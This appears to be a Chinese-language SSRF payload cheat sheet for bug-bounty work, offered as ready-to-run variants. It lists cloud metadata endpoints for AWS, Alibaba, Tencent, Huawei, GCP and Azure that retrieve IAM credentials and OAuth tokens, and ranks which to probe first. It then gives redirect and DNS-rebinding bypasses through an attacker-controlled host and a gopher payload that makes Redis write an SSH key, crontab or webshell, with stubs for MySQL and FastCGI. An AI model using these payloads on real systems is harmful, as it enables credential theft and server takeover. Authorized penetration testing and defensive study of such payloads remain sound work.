# payload 原文 · ssrf-cloud-metadata

> 来源：DJ 原包 ssrf-cloud-metadata.md，代码块原样搬入（13 块 / 34 行）。
> 用法：`payload形态库.md` 讲形态分类；本文件给**可直接跑的具体变体**。不要通读，按需 grep。


## 2.1 AWS EC2

```text
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/meta-data/iam/security-credentials/<role-name>
```

```text
PUT http://169.254.169.254/latest/api/token
Header: X-aws-ec2-metadata-token-ttl-seconds: 21600
→ 返回 token → 再用 token 访问 metadata
```


## 2.2 阿里云 ECS

```text
http://100.100.100.200/latest/meta-data/
http://100.100.100.200/latest/meta-data/ram/security-credentials/
http://100.100.100.200/latest/meta-data/ram/security-credentials/<role-name>
```


## 2.3 腾讯云 CVM

```text
http://metadata.tencentyun.com/latest/meta-data/
http://metadata.tencentyun.com/latest/meta-data/cam/security-credentials/
http://metadata.tencentyun.com/latest/meta-data/cam/security-credentials/<role-name>
```


## 2.4 华为云 ECS

```text
http://169.254.169.254/latest/meta-data/
```


## 2.5 GCP

```text
http://metadata.google.internal/computeMetadata/v1/
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
```


## 2.6 Azure

```text
http://169.254.169.254/metadata/instance?api-version=2021-02-01
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/
```


## 2.7 探测顺序（企业 SRC 高频优先）

```text
1. 阿里云 100.100.100.200  (中国企业 SRC 最多)
2. 腾讯云 metadata.tencentyun.com
3. AWS 169.254.169.254
4. 华为云 169.254.169.254
5. GCP metadata.google.internal (带 header)
6. Azure 169.254.169.254 (带 header)
```


## 3.2 重定向绕过

```text
攻击者服务器: https://attacker/redirect → 302 → http://169.254.169.254/latest/meta-data/
SSRF 入口: https://attacker/redirect (合法)
后端 fetch 后跟随 302 → 访问 metadata
```


## 3.3 DNS Rebinding（最强绕过）

```text
1. 攻击者控制 DNS 服务器
2. 第 1 次 DNS 解析 rebind.attacker.com → 1.2.3.4 (合法公网)
3. 后端校验 IP 通过
4. 第 2 次 DNS 解析（fetch 时）rebind.attacker.com → 169.254.169.254 (metadata)
5. fetch 实际访问 metadata
```


## 4.1 Gopher 攻击 Redis（写 SSH key / crontab / webshell）

```text
gopher://127.0.0.1:6379/_*1%0d%0a$8%0d%0aflushall%0d%0a*3%0d%0a$3%0d%0aset%0d%0a$1%0d%0a1%0d%0a$NN%0d%0a<SSH公钥或crontab或webshell>%0d%0a*4%0d%0a$6%0d%0aconfig%0d%0a$3%0d%0aset%0d%0a$3%0d%0adir%0d%0a$N%0d%0a<目标路径>%0d%0a*4%0d%0a$6%0d%0aconfig%0d%0a$3%0d%0aset%0d%0a$10%0d%0adbfilename%0d%0a$N%0d%0a<文件名>%0d%0a*1%0d%0a$4%0d%0asave%0d%0a
```


## 4.2 Gopher 攻击 MySQL

```text
gopher://127.0.0.1:3306/_<mysql协议payload>
```


## 4.3 Gopher 攻击 FastCGI

```text
gopher://127.0.0.1:9000/_<fastcgi协议payload>
```
